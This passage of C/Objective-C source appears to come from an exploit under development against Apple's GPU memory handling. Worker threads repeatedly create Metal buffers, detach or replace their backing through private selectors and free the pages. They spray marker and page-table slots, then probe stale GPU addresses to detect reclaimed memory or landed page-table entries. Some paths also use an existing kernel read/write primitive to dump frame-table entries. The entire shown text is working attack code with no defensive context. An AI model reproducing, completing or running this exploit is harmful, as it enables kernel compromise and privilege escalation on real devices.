                                int *first_idx, uint32_t *first_val,
                                bool *has_pte, bool *has_rec, bool *has_data,
                                bool *has_other, bool *has_magic, bool *has_zero,
                                bool *has_new, uint32_t magic)
{
    *category = 0;
    *first_idx = -1;
    *first_val = 0;
    *has_pte = *has_rec = *has_data = *has_other = false;
    *has_magic = *has_zero = *has_new = false;
    for (unsigned i = 0; i < n; i++) {
        uint32_t v = w[i];
        if (v == magic) {
            *has_magic = true;
            continue;
        }
        if (v == FL_STALE_NEW_MARKER) {
            *has_new = true;
            if (*first_idx < 0) {
                *first_idx = (int)i;
                *first_val = v;
            }
            continue;
        }
        if (v == 0) {
            *has_zero = true;
            continue;
        }
        bool rec = fl_stale_is_rec_marker(v);
        bool data = (v == FL_STALE_DATA_MARKER);
        bool pte = fl_stale_is_pte_word(v, magic);
        if (rec) *has_rec = true;
        else if (data) *has_data = true;
        else if (pte) *has_pte = true;
        else *has_other = true;
        if (*first_idx < 0) {
            *first_idx = (int)i;
            *first_val = v;
        }
    }
    if (*has_pte) *category = 4;          // PTE_LANDED
    else if (*has_rec) *category = 2;     // recycled marker
    else if (*has_data) *category = 3;    // recycled data page marker
    else if (*has_other) *category = 5;   // unknown non-magic
    else if (*has_new && !*has_magic && !*has_zero) *category = 7; // remapped to new backing
    else if (*has_zero && (*has_magic || *has_new)) *category = 6; // mixed
    else if (*has_zero) *category = 1;    // zero
    else if (*has_new && *has_magic) *category = 6;
    else *category = 0;                   // all magic
}

static void fl_stale_account38(int category)
{
    int s = atomic_load_explicit(&gFL_StaleStrategy, memory_order_relaxed);
    int ph = atomic_load_explicit(&gFL_StalePhase, memory_order_relaxed);
    if (s < 0 || s >= FL_V38_STRATS) s = 0;
    if (ph < 0 || ph >= FL_V38_PHASES) ph = 0;
    atomic_fetch_add_explicit(&gFL_S38Raw[s], 1, memory_order_relaxed);
    atomic_fetch_add_explicit(&gFL_P38Raw[ph], 1, memory_order_relaxed);
    switch (category) {
    case 0:
        atomic_fetch_add_explicit(&gFL_S38Magic[s], 1, memory_order_relaxed);
        atomic_fetch_add_explicit(&gFL_P38Magic[ph], 1, memory_order_relaxed);
        break;
    case 1:
        atomic_fetch_add_explicit(&gFL_S38Zero[s], 1, memory_order_relaxed);
        atomic_fetch_add_explicit(&gFL_P38Zero[ph], 1, memory_order_relaxed);
        break;
    case 2:
        atomic_fetch_add_explicit(&gFL_S38Rec[s], 1, memory_order_relaxed);
        atomic_fetch_add_explicit(&gFL_P38Rec[ph], 1, memory_order_relaxed);
        break;
    case 3:
        atomic_fetch_add_explicit(&gFL_S38Data[s], 1, memory_order_relaxed);
        atomic_fetch_add_explicit(&gFL_P38Data[ph], 1, memory_order_relaxed);
        break;
    case 4:
        atomic_fetch_add_explicit(&gFL_S38Pte[s], 1, memory_order_relaxed);
        atomic_fetch_add_explicit(&gFL_P38Pte[ph], 1, memory_order_relaxed);
        break;
    case 5:
    case 6:
        atomic_fetch_add_explicit(&gFL_S38Other[s], 1, memory_order_relaxed);
        atomic_fetch_add_explicit(&gFL_P38Other[ph], 1, memory_order_relaxed);
        break;
    case 7:
        atomic_fetch_add_explicit(&gFL_S38New[s], 1, memory_order_relaxed);
        atomic_fetch_add_explicit(&gFL_P38New[ph], 1, memory_order_relaxed);
        break;
    default:
        break;
    }
}

static void *unpin_gpu_worker(void *arg)
{
    (void)arg;
    id<MTLDevice> device = gMTLDevice;
    if (!device || !gFLGMMU || !gPageSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed))
            fl_sleep_ms(1);
        return NULL;
    }
    const size_t pg = gPageSize;
    const size_t words = pg / sizeof(uint32_t);
    unsigned long i = 0;
    int errLogged = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        @autoreleasepool {
            uint8_t *p = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                              MAP_PRIVATE | MAP_ANON, -1, 0);
            if (p == MAP_FAILED) {
                usleep(100);
                continue;
            }
            const uint32_t magic = 0xA1B2C3D4u ^ (uint32_t)i;
            uint32_t *wp = (uint32_t *)p;
            for (size_t k = 0; k < words; k++) wp[k] = magic;
            __asm__ volatile("" ::: "memory");

            id<MTLBuffer> victim =
                [device newBufferWithBytesNoCopy:p
                                          length:pg
                                         options:MTLResourceStorageModeShared
                                     deallocator:^(void *q, NSUInteger l) {
                (void)q; (void)l;
                atomic_fetch_add_explicit(&gFL_V64Deallocs, 1,
                                          memory_order_relaxed);
            }];
            if (!victim) {
                munmap(p, pg);
                usleep(200);
                i++;
                continue;
            }
            NSError *err = nil;
            BOOL ok = [gFLGMMU legacyCopyFrom:victim words:words error:&err];
            if (!ok) {
                if (!errLogged) {
                    errLogged = 1;
                    fl_log("v1.11 prime failed: %s",
                           err ? err.localizedDescription.UTF8String : "?");
                }
                victim = nil;
                munmap(p, pg);
                usleep(200);
                i++;
                continue;
            }
            munmap(p, pg);
            victim = nil;
            atomic_fetch_add_explicit(&gFL_V64Attempts, 1,
                                      memory_order_relaxed);
            sched_yield();
        }
        i++;
    }
    return NULL;
}

static void *stale_raw_worker(void *arg)
{
    (void)arg;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        uint64_t va_base = atomic_load_explicit(&gFL_StaleVA, memory_order_acquire);
        uint64_t span = atomic_load_explicit(&gFL_StaleSpan, memory_order_relaxed);
        uint64_t vpg = atomic_load_explicit(&gFL_StalePageSize, memory_order_relaxed);
        uint64_t va = va_base;
        unsigned long probe_idx = 0;
        if (va_base && span && vpg) {
            unsigned long npages = (unsigned long)(span / vpg);
            if (npages > 1) {
                probe_idx = atomic_fetch_add_explicit(&gFL_StaleProbeIdx, 1,
                                                      memory_order_relaxed) % npages;
                va = va_base + (uint64_t)probe_idx * vpg;
            }
        }
        if (va_base && gFLGMMU) {
            @autoreleasepool {
                uint32_t words[32];
                memset(words, 0, sizeof(words));
                NSString *why = nil;
                if ([gFLGMMU rawReadAtAddress:va words:words count:32
                                  errorString:&why]) {
                    uint64_t now = fl_now_ns();
                    uint64_t start = atomic_load_explicit(&gFL_StaleDetachNs,
                                                          memory_order_relaxed);
                    uint64_t age_us = (start && now > start) ? (now - start) / 1000ULL : 0;
                    uint32_t magic = atomic_load_explicit(&gFL_StaleMagic,
                                                          memory_order_relaxed);
                    unsigned long cyc = (unsigned long)atomic_load_explicit(
                        &gFL_StaleCycle, memory_order_relaxed);
                    int category = 0, first_idx = -1;
                    uint32_t first_val = 0;
                    bool has_pte, has_rec, has_data, has_other, has_magic, has_zero, has_new;
                    fl_stale_scan_words(words, 32, &category, &first_idx,
                                        &first_val, &has_pte, &has_rec,
                                        &has_data, &has_other, &has_magic,
                                        &has_zero, &has_new, magic);
                    fl_stale_account38(category);
                    unsigned long n = 0;
                    switch (category) {
                    case 0:
                        n = atomic_fetch_add_explicit(&gFL_StaleRawMagic, 1,
                                                      memory_order_relaxed) + 1;
                        (void)n;
                        break;
                    case 1:
                        n = atomic_fetch_add_explicit(&gFL_StaleRawZero, 1,
                                                      memory_order_relaxed) + 1;
                        fl_stale_set_first(&gFL_StaleFirstZeroUs, age_us);
                        if (n <= 4)
                            fl_log("v1.11 raw ZERO cyc=%lu age_us=%llu idx=%lu va=0x%llx",
                                   cyc, (unsigned long long)age_us,
                                   probe_idx, (unsigned long long)va);
                        break;
                    case 2:
                        n = atomic_fetch_add_explicit(&gFL_StaleRawMarker, 1,
                                                      memory_order_relaxed) + 1;
                        fl_stale_set_first(&gFL_StaleFirstMarkerUs, age_us);
                        if (n <= 8)
                            fl_log("v1.11 raw RECYCLE-MARKER cyc=%lu age_us=%llu idx=%lu va=0x%llx widx=%d val=0x%08x w0=%08x w1=%08x w2=%08x",
                                   cyc, (unsigned long long)age_us,
                                   probe_idx,
                                   (unsigned long long)va, first_idx, first_val,
                                   words[0], words[1], words[2]);
                        break;
                    case 3:
                        n = atomic_fetch_add_explicit(&gFL_StaleRawData, 1,
                                                      memory_order_relaxed) + 1;
                        fl_stale_set_first(&gFL_StaleFirstDataUs, age_us);
                        if (n <= 8)
                            fl_log("v1.11 raw DATA-MARKER cyc=%lu age_us=%llu idx=%lu va=0x%llx widx=%d val=0x%08x w0=%08x w1=%08x w2=%08x",
                                   cyc, (unsigned long long)age_us,
                                   probe_idx,
                                   (unsigned long long)va, first_idx, first_val,
                                   words[0], words[1], words[2]);
                        break;
                    case 4:
                        n = atomic_fetch_add_explicit(&gFL_StaleRawPte, 1,
                                                      memory_order_relaxed) + 1;
                        fl_stale_set_first(&gFL_StaleFirstPteUs, age_us);
                        if (n <= 16)
                            fl_log("v1.11 raw PTE_LANDED? cyc=%lu age_us=%llu idx=%lu va=0x%llx widx=%d val=0x%08x w0=%08x w1=%08x w2=%08x w3=%08x w4=%08x",
                                   cyc, (unsigned long long)age_us,
                                   probe_idx,
                                   (unsigned long long)va, first_idx, first_val,
                                   words[0], words[1], words[2], words[3],
                                   words[4]);
                        break;
                    case 5:
                        n = atomic_fetch_add_explicit(&gFL_StaleRawOther, 1,
                                                      memory_order_relaxed) + 1;
                        fl_stale_set_first(&gFL_StaleFirstOtherUs, age_us);
                        if (n <= 16)
                            fl_log("v1.11 raw OTHER cyc=%lu age_us=%llu idx=%lu va=0x%llx widx=%d val=0x%08x w0=%08x w1=%08x w2=%08x w3=%08x",
                                   cyc, (unsigned long long)age_us,
                                   probe_idx,
                                   (unsigned long long)va, first_idx, first_val,
                                   words[0], words[1], words[2], words[3]);
                        break;
                    case 6:
                        atomic_fetch_add_explicit(&gFL_StaleRawMixed, 1,
                                                  memory_order_relaxed);
                        break;
                    case 7:
                        n = atomic_fetch_add_explicit(&gFL_StaleRawNew, 1,
                                                      memory_order_relaxed) + 1;
                        if (n <= 8)
                            fl_log("v1.11 raw NEW-BACKING cyc=%lu age_us=%llu va=0x%llx val=0x%08x w0=%08x w1=%08x",
                                   cyc, (unsigned long long)age_us,
                                   (unsigned long long)va, first_val,
                                   words[0], words[1]);
                        break;
                    default:
                        break;
                    }
                    atomic_fetch_add_explicit(&gFL_StaleRawProbes, 1,
                                              memory_order_relaxed);
                } else {
                    unsigned long e = atomic_fetch_add_explicit(
                        &gFL_StaleProbeErr, 1, memory_order_relaxed) + 1;
                    if (e <= 2 && atomic_exchange_explicit(
                            &gFL_StaleProbeErrLogged, 1,
                            memory_order_relaxed) == 0) {
                        fl_log("v1.11 raw probe error: %s",
                               why ? why.UTF8String : "?");
                    }
                }
            }
        }
        uint64_t va2 = atomic_load_explicit(&gFL_StaleVA2, memory_order_acquire);
        if (va2 && va_base && span && vpg)
            va2 += (uint64_t)probe_idx * vpg;
        if (va2 && va2 != va && gFLGMMU) {
            @autoreleasepool {
                uint32_t w2[32];
                memset(w2, 0, sizeof(w2));
                NSString *why2 = nil;
                if ([gFLGMMU rawReadAtAddress:va2 words:w2 count:32
                                  errorString:&why2]) {
                    atomic_fetch_add_explicit(&gFL_StaleVA2Probes, 1,
                                              memory_order_relaxed);
                    if (w2[0] == FL_STALE_NEW_MARKER) {
                        unsigned long n2 = atomic_fetch_add_explicit(
                            &gFL_StaleVA2New, 1, memory_order_relaxed) + 1;
                        if (n2 <= 8) {
                            int lg = atomic_fetch_add_explicit(&gFL_StaleVA2Logs, 1,
                                                               memory_order_relaxed);
                            if (lg < 8)
                                fl_log("v1.11 VA2-NEW cyc=%lu va2=0x%llx val=0x%08x",
                                       (unsigned long)atomic_load_explicit(
                                           &gFL_StaleCycle, memory_order_relaxed),
                                       (unsigned long long)va2, w2[0]);
                        }
                    } else if (w2[0] != 0) {
                        unsigned long n2 = atomic_fetch_add_explicit(
                            &gFL_StaleVA2Other, 1, memory_order_relaxed) + 1;
                        if (n2 <= 4)
                            fl_log("v1.11 VA2-OTHER cyc=%lu va2=0x%llx val=0x%08x",
                                   (unsigned long)atomic_load_explicit(
                                       &gFL_StaleCycle, memory_order_relaxed),
                                   (unsigned long long)va2, w2[0]);
                    }
                }
            }
        }
        usleep(50);
    }
    return NULL;
}

typedef kern_return_t (*fl_detach_imp_t)(id, SEL);

static kern_return_t fl_stale_call_detach(id obj, SEL sel)
{
    IMP imp = [obj methodForSelector:sel];
    if (!imp) return (kern_return_t)-1;
    fl_detach_imp_t fn = (fl_detach_imp_t)(void *)imp;
    return fn(obj, sel);
}

typedef BOOL (*fl_replace_imp_t)(id, SEL, void *, NSUInteger, void (^)(void));

static BOOL fl_stale_call_replace(id obj, SEL sel, void *ptr, NSUInteger len,
                                  void (^dealloc)(void))
{
    IMP imp = [obj methodForSelector:sel];
    if (!imp) return NO;
    fl_replace_imp_t fn = (fl_replace_imp_t)(void *)imp;
    return fn(obj, sel, ptr, len, dealloc);
}

static void fl_v40_fte_log(const char *stage, unsigned long cyc, int strat,
                           uint64_t pa, uint64_t oldva, id<MTLBuffer> victim)
{
#if SPTM_FL_HAVE_TERMINUS
    if (!fl_v40_krw_active() || !pa) return;
    uint64_t lo = 0, hi = 0;
    if (!fl_v40_fte_raw(pa, &lo, &hi)) {
        fl_log("v1.11 fte cyc=%lu S%d stage=%s pa=0x%llx read_failed",
               cyc, strat, stage, (unsigned long long)pa);
        return;
    }
    uint64_t gva = victim ? (uint64_t)victim.gpuAddress : 0;
    uintptr_t cptr = victim ? (uintptr_t)victim.contents : 0;
    fl_log("v1.11 fte cyc=%lu S%d stage=%s oldva=0x%llx va=0x%llx cptr=0x%lx "
           "pa=0x%llx lo=0x%016llx hi=0x%016llx type=0x%02x flags=0x%02x lock=0x%04x",
           cyc, strat, stage, (unsigned long long)oldva,
           (unsigned long long)gva, (unsigned long)cptr,
           (unsigned long long)pa, (unsigned long long)lo,
           (unsigned long long)hi, (unsigned)((lo >> 16) & 0xff),
           (unsigned)((lo >> 24) & 0xff), (unsigned)(lo & 0xffff));
#else
    (void)stage; (void)cyc; (void)strat; (void)pa; (void)oldva; (void)victim;
#endif
}

static void fl_stale_log_backing_selectors(id obj)
{
    Class cls = object_getClass(obj);
    int logged = 0;
    for (int depth = 0; cls && depth < 8 && logged < 24; depth++) {
        unsigned int count = 0;
        Method *methods = class_copyMethodList(cls, &count);
        for (unsigned int i = 0; i < count && logged < 24; i++) {
            const char *name = sel_getName(method_getName(methods[i]));
            if (name && (strcasestr(name, "detach") ||
                         strcasestr(name, "backing") ||
                         strcasestr(name, "replace"))) {
                fl_log("v1.11 class %s selector %s", class_getName(cls), name);
                logged++;
            }
        }
        free(methods);
        cls = class_getSuperclass(cls);
    }
}

static void *stale_gpu_worker(void *arg)
{
    (void)arg;
    id<MTLDevice> device = gMTLDevice;
    const size_t pg = gPageSize;
    const uint32_t magic = FL_STALE_MAGIC;
    const size_t npages = 128; // 2 MiB batch: exercises batched IOGPU unmap/TLBI
    SEL detachSel = sel_registerName("detachBacking");
    SEL replaceSel = sel_registerName("replaceBackingWithBytesNoCopy:length:deallocator:");
    bool loggedClass = false;
    bool loggedPrimeErr = false;
    bool loggedDetachErr = false;
    bool loggedReplaceErr = false;
    bool loggedStrat[FL_V38_STRATS] = {false, false, false, false};
    unsigned long round = 0;

    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        if (!device || !gFLGMMU || !pg || pg < 128) {
            fl_sleep_ms(1);
            continue;
        }
        @autoreleasepool {
            const size_t vbytes = npages * pg;
            uint8_t *anon = mmap(NULL, vbytes, PROT_READ | PROT_WRITE,
                                 MAP_PRIVATE | MAP_ANON, -1, 0);
            uint8_t *newback = mmap(NULL, vbytes, PROT_READ | PROT_WRITE,
                                    MAP_PRIVATE | MAP_ANON, -1, 0);
            if (anon == MAP_FAILED || newback == MAP_FAILED) {
                if (anon != MAP_FAILED) munmap(anon, vbytes);
                if (newback != MAP_FAILED) munmap(newback, vbytes);
                fl_sleep_ms(1);
                continue;
            }
            const size_t nwords = vbytes / sizeof(uint32_t);
            uint32_t *wp = (uint32_t *)anon;
            uint32_t *np = (uint32_t *)newback;
            for (size_t i = 0; i < nwords; i++) {
                wp[i] = magic;
                np[i] = FL_STALE_NEW_MARKER;
            }
            __asm__ volatile("" ::: "memory");

            const unsigned long cyc = atomic_fetch_add_explicit(
                &gFL_StaleCycles, 1, memory_order_relaxed) + 1;
            const int strategy = (int)((cyc - 1) & 3u);
            const bool do_log_fte = (cyc <= 8 || (cyc % 32) == 0);
            const size_t sample_pg = npages / 2;
            uint64_t victim_pa = 0;
#if SPTM_FL_HAVE_TERMINUS
            if (fl_v40_krw_active()) {
                uint64_t leaf_pa = 0;
                (void)fl_krw_probe_page_pa((uint64_t)(anon + sample_pg * pg),
                                           &victim_pa, &leaf_pa);
            }
#endif
            id<MTLBuffer> victim =
                [device newBufferWithBytesNoCopy:anon
                                          length:vbytes
                                         options:MTLResourceStorageModeShared
                                     deallocator:^(void *pointer,
                                                   NSUInteger length) {
                (void)pointer;
                (void)length;
                atomic_fetch_add_explicit(&gFL_StaleVictimDeallocs, 1,
                                          memory_order_relaxed);
            }];
            if (!victim) {
                munmap(anon, vbytes);
                munmap(newback, vbytes);
                fl_sleep_ms(1);
                continue;
            }
            NSError *err = nil;
            BOOL ok = [gFLGMMU legacyCopyFrom:victim words:nwords error:&err];
            uint32_t got = 0;
            if (gFLGMMU.scratch)
                got = *(uint32_t *)gFLGMMU.scratch.contents;
            if ((!ok || got != magic) && !loggedPrimeErr) {
                loggedPrimeErr = true;
                fl_log("v1.11 prime failed ok=%d got=0x%08x exp=0x%08x err=%s",
                       ok ? 1 : 0, got, magic,
                       err ? err.localizedDescription.UTF8String : "?");
            }
            uint64_t va = (uint64_t)victim.gpuAddress;
            atomic_store_explicit(&gFL_StaleMagic, magic, memory_order_relaxed);
            atomic_store_explicit(&gFL_StaleCycle, cyc, memory_order_relaxed);
            atomic_store_explicit(&gFL_StaleStrategy, strategy, memory_order_relaxed);
            atomic_store_explicit(&gFL_StaleSpan, (uint64_t)vbytes, memory_order_release);
            atomic_store_explicit(&gFL_StalePageSize, (uint64_t)pg, memory_order_release);
            atomic_store_explicit(&gFL_StaleVA, va, memory_order_release);
            atomic_store_explicit(&gFL_StaleVA2, 0, memory_order_release);
            atomic_store_explicit(&gFL_StalePhase, 0, memory_order_relaxed);
            atomic_store_explicit(&gFL_StaleDetachNs, fl_now_ns(),
                                  memory_order_relaxed);
            if (do_log_fte)
                fl_v40_fte_log("pre", cyc, strategy, victim_pa, va, victim);

            bool canDetach = [victim respondsToSelector:detachSel];
            bool canReplace = [victim respondsToSelector:replaceSel];
            if (!loggedClass) {
                loggedClass = true;
                fl_log("v1.11 victim class=%s detach_responds=%d replace_responds=%d diag_krw=%d pages=%zu bytes=%zu",
                       class_getName([victim class]), canDetach ? 1 : 0,
                       canReplace ? 1 : 0, fl_v40_krw_active() ? 1 : 0,
                       npages, vbytes);
                if (!canDetach || !canReplace)
                    fl_stale_log_backing_selectors(victim);
            }
            int detachRet = -1;
            if (canDetach) {
                atomic_fetch_add_explicit(&gFL_StaleDetachAttempts, 1,
                                          memory_order_relaxed);
                detachRet = (int)fl_stale_call_detach(victim, detachSel);
                if (detachRet != 0) {
                    atomic_fetch_add_explicit(&gFL_StaleDetachOK, 1,
                                              memory_order_relaxed);
                } else {
                    atomic_fetch_add_explicit(&gFL_StaleDetachErr, 1,
                                              memory_order_relaxed);
                    if (!loggedDetachErr) {
                        loggedDetachErr = true;
                        fl_log("v1.11 detachBacking returned 0");
                    }
                }
            } else if (atomic_exchange_explicit(
                           &gFL_StaleDetachUnsupportedLogged, 1,
                           memory_order_relaxed) == 0) {
                fl_log("v1.11 detachBacking unsupported");
            }
            if (do_log_fte)
                fl_v40_fte_log("post_detach", cyc, strategy, victim_pa, va, victim);

            unsigned long old_before = atomic_load_explicit(
                &gFL_StaleVictimDeallocs, memory_order_relaxed);
            BOOL replaced = NO;
            int replaceRet = 0;
            if (canReplace) {
                atomic_fetch_add_explicit(&gFL_StaleReplaceAttempts, 1,
                                          memory_order_relaxed);
                void (^newDealloc)(void) = ^{
                    atomic_fetch_add_explicit(&gFL_StaleNewDeallocs, 1,
                                              memory_order_relaxed);
                };
                replaced = fl_stale_call_replace(victim, replaceSel,
                                                 newback, vbytes, newDealloc);
                replaceRet = replaced ? 1 : 0;
                if (replaced) {
                    atomic_fetch_add_explicit(&gFL_StaleReplaceOK, 1,
                                              memory_order_relaxed);
                } else {
                    atomic_fetch_add_explicit(&gFL_StaleReplaceFail, 1,
                                              memory_order_relaxed);
                    if (!loggedReplaceErr) {
                        loggedReplaceErr = true;
                        fl_log("v1.11 replaceBackingWithBytesNoCopy failed");
                    }
                }
            } else if (atomic_exchange_explicit(
                           &gFL_StaleReplaceUnsupportedLogged, 1,
                           memory_order_relaxed) == 0) {
                fl_log("v1.11 replaceBackingWithBytesNoCopy unsupported");
            }
            unsigned long old_after = atomic_load_explicit(
                &gFL_StaleVictimDeallocs, memory_order_relaxed);
            unsigned long old_seen = old_before;
            if (old_after > old_seen) {
                atomic_fetch_add_explicit(&gFL_StaleOldDeallocAtReplace, 1,
                                          memory_order_relaxed);
                old_seen = old_after;
            }
            uint64_t gva_after = (uint64_t)victim.gpuAddress;
            uintptr_t cptr_after = (uintptr_t)victim.contents;
            if (gva_after && gva_after != va)
                atomic_store_explicit(&gFL_StaleVA2, gva_after, memory_order_release);
            if (!loggedStrat[strategy] || (gva_after != va && cyc < 1000)) {
                if (!loggedStrat[strategy]) loggedStrat[strategy] = true;
                fl_log("v1.11 strategy=%d first_cycle=%lu detach_ret=%d replace_ret=%d olddec_early=%d va=0x%llx gva_after=0x%llx cptr_after=0x%lx",
                       strategy, cyc, detachRet, replaceRet,
                       old_after > old_before ? 1 : 0,
                       (unsigned long long)va,
                       (unsigned long long)gva_after,
                       (unsigned long)cptr_after);
            }
            if (do_log_fte)
                fl_v40_fte_log("post_replace", cyc, strategy, victim_pa, va, victim);

            bool old_mapped = true;
            if (strategy >= 2) {
                atomic_store_explicit(&gFL_StalePhase, 0, memory_order_relaxed);
                usleep(8000);
                if (do_log_fte)
                    fl_v40_fte_log("post_hold8ms", cyc, strategy, victim_pa, va, victim);
            }
            kern_return_t mret = 0;
            int merr = 0;
            if (strategy == 0 || strategy == 2) {
                errno = 0;
                if (munmap(anon, vbytes) != 0) merr = errno;
                old_mapped = false;
            } else {
                errno = 0;
                mret = madvise(anon, vbytes, MADV_FREE);
                merr = errno;
                if (mret != 0 && atomic_exchange_explicit(
                        &gFL_S38MadvErrLogged[strategy], 1,
                        memory_order_relaxed) == 0) {
                    fl_log("v1.11 strategy=%d madvise(MADV_FREE) err=%d",
                           strategy, merr);
                }
            }
            (void)mret;
            (void)merr;
            if (do_log_fte)
                fl_v40_fte_log("post_free", cyc, strategy, victim_pa, va, victim);
            atomic_store_explicit(&gFL_StalePhase, 1, memory_order_relaxed);

            // Phase 1 reclaim bursts: 16 marker pages + 24 leaf-table pages.
            for (int r = 0; r < 5 &&
                 !atomic_load_explicit(&gFL_Stop, memory_order_relaxed); r++) {
                void *marks[16] = {0};
                uint32_t marker = FL_STALE_REC_BASE |
                                  (uint32_t)((cyc + (unsigned long)r) & 0xFFu);
                for (int i = 0; i < 16; i++) {
                    uint8_t *m = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                                      MAP_PRIVATE | MAP_ANON, -1, 0);
                    if (m != MAP_FAILED) {
                        uint32_t *mw = (uint32_t *)m;
                        for (size_t k = 0; k < pg / 4; k++) mw[k] = marker;
                        marks[i] = m;
                        atomic_fetch_add_explicit(&gFL_StaleMarkerAllocs, 1,
                                                  memory_order_relaxed);
                    }
                }
                usleep(5000);
                for (int i = 0; i < 16; i++) {
                    if (marks[i]) munmap(marks[i], pg);
                }
                if (gPTBase && gTwigSpan) {
                    size_t baseSlot = 8 + ((size_t)(round + (unsigned long)r) * 24u) % 64u;
                    uint8_t *slots[24] = {0};
                    for (int j = 0; j < 24; j++) {
                        size_t slotIdx = baseSlot + (size_t)j;
                        if (slotIdx >= 72) slotIdx -= 64;
                        uint8_t *slot = gPTBase + slotIdx * gTwigSpan;
                        uint8_t *mp = mmap(slot, pg, PROT_READ | PROT_WRITE,
                                           MAP_FIXED | MAP_PRIVATE | MAP_ANON,
                                           -1, 0);
                        if (mp != MAP_FAILED) {
                            *(volatile uint32_t *)mp = FL_STALE_DATA_MARKER;
                            mp[pg - 1] = 0xA5;
                            slots[j] = slot;
                            atomic_fetch_add_explicit(&gFL_StaleTwigAllocs, 1,
                                                      memory_order_relaxed);
                        }
                    }
                    usleep(8000);
                    for (int j = 0; j < 24; j++) {
                        if (slots[j]) {
                            (void)mmap(slots[j], pg, PROT_NONE,
                                       MAP_FIXED | MAP_PRIVATE | MAP_ANON,
                                       -1, 0);
                        }
                    }
                }
                usleep(1000);
            }
            round++;
            unsigned long old_p1 = atomic_load_explicit(
                &gFL_StaleVictimDeallocs, memory_order_relaxed);
            if (old_p1 > old_seen) {
                atomic_fetch_add_explicit(&gFL_StaleOldDeallocPhase1, 1,
                                          memory_order_relaxed);
                old_seen = old_p1;
            }
            if (do_log_fte)
                fl_v40_fte_log("phase1_end", cyc, strategy, victim_pa, va, victim);

            victim = nil;
            atomic_store_explicit(&gFL_StalePhase, 2, memory_order_relaxed);
            unsigned long old_rel = atomic_load_explicit(
                &gFL_StaleVictimDeallocs, memory_order_relaxed);
            if (old_rel > old_seen) {
                atomic_fetch_add_explicit(&gFL_StaleOldDeallocAtRelease, 1,
                                          memory_order_relaxed);
                old_seen = old_rel;
            }

            // Phase 2 reclaim bursts after releasing the replaced buffer.
            for (int r = 0; r < 5 &&
                 !atomic_load_explicit(&gFL_Stop, memory_order_relaxed); r++) {
                void *marks[16] = {0};
                uint32_t marker = FL_STALE_REC_BASE |
                                  (uint32_t)((cyc + 100UL + (unsigned long)r) & 0xFFu);
                for (int i = 0; i < 16; i++) {
                    uint8_t *m = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                                      MAP_PRIVATE | MAP_ANON, -1, 0);
                    if (m != MAP_FAILED) {
                        uint32_t *mw = (uint32_t *)m;
                        for (size_t k = 0; k < pg / 4; k++) mw[k] = marker;
                        marks[i] = m;
                        atomic_fetch_add_explicit(&gFL_StaleMarkerAllocs, 1,
                                                  memory_order_relaxed);
                    }
                }
                usleep(5000);
                for (int i = 0; i < 16; i++) {
                    if (marks[i]) munmap(marks[i], pg);
                }
                if (gPTBase && gTwigSpan) {
                    size_t baseSlot = 8 + ((size_t)(round + (unsigned long)r) * 24u) % 64u;
                    uint8_t *slots[24] = {0};
                    for (int j = 0; j < 24; j++) {
                        size_t slotIdx = baseSlot + (size_t)j;
                        if (slotIdx >= 72) slotIdx -= 64;
                        uint8_t *slot = gPTBase + slotIdx * gTwigSpan;
                        uint8_t *mp = mmap(slot, pg, PROT_READ | PROT_WRITE,
                                           MAP_FIXED | MAP_PRIVATE | MAP_ANON,
                                           -1, 0);
                        if (mp != MAP_FAILED) {
                            *(volatile uint32_t *)mp = FL_STALE_DATA_MARKER;
                            mp[pg - 1] = 0xA5;
                            slots[j] = slot;
                            atomic_fetch_add_explicit(&gFL_StaleTwigAllocs, 1,
                                                      memory_order_relaxed);
                        }
                    }
                    usleep(8000);
                    for (int j = 0; j < 24; j++) {
                        if (slots[j]) {
                            (void)mmap(slots[j], pg, PROT_NONE,
                                       MAP_FIXED | MAP_PRIVATE | MAP_ANON,
                                       -1, 0);
                        }
                    }
                }
                usleep(1000);
            }
            usleep(60000);
            if (do_log_fte)
                fl_v40_fte_log("phase2_end", cyc, strategy, victim_pa, va, NULL);
            atomic_store_explicit(&gFL_StaleVA, 0, memory_order_release);
            atomic_store_explicit(&gFL_StaleVA2, 0, memory_order_release);
            atomic_store_explicit(&gFL_StaleSpan, 0, memory_order_release);
            atomic_store_explicit(&gFL_StalePageSize, 0, memory_order_release);
            if (old_mapped) munmap(anon, vbytes);
            munmap(newback, vbytes);
            usleep(5000);
        }
    }
    return NULL;
}

static void fl_stale_log_stats(void)
{
    uint64_t fm = atomic_load_explicit(&gFL_StaleFirstMarkerUs, memory_order_relaxed);
    uint64_t fd = atomic_load_explicit(&gFL_StaleFirstDataUs, memory_order_relaxed);
    uint64_t fp = atomic_load_explicit(&gFL_StaleFirstPteUs, memory_order_relaxed);
    uint64_t fz = atomic_load_explicit(&gFL_StaleFirstZeroUs, memory_order_relaxed);
    uint64_t fo = atomic_load_explicit(&gFL_StaleFirstOtherUs, memory_order_relaxed);
    fl_log("v1.11 cyc=%lu detach=%lu/%lu/%lu replace=%lu/%lu/%lu olddec=%lu/%lu/%lu/%lu newdec=%lu raw=%lu magic=%lu zero=%lu new=%lu rec=%lu data=%lu pte=%lu other=%lu mixed=%lu err=%lu",
           atomic_load_explicit(&gFL_StaleCycles, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleDetachAttempts, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleDetachOK, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleDetachErr, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleReplaceAttempts, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleReplaceOK, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleReplaceFail, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleOldDeallocAtReplace, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleOldDeallocPhase1, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleOldDeallocAtRelease, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleVictimDeallocs, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleNewDeallocs, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleRawProbes, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleRawMagic, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleRawZero, memory_order_relaxed),
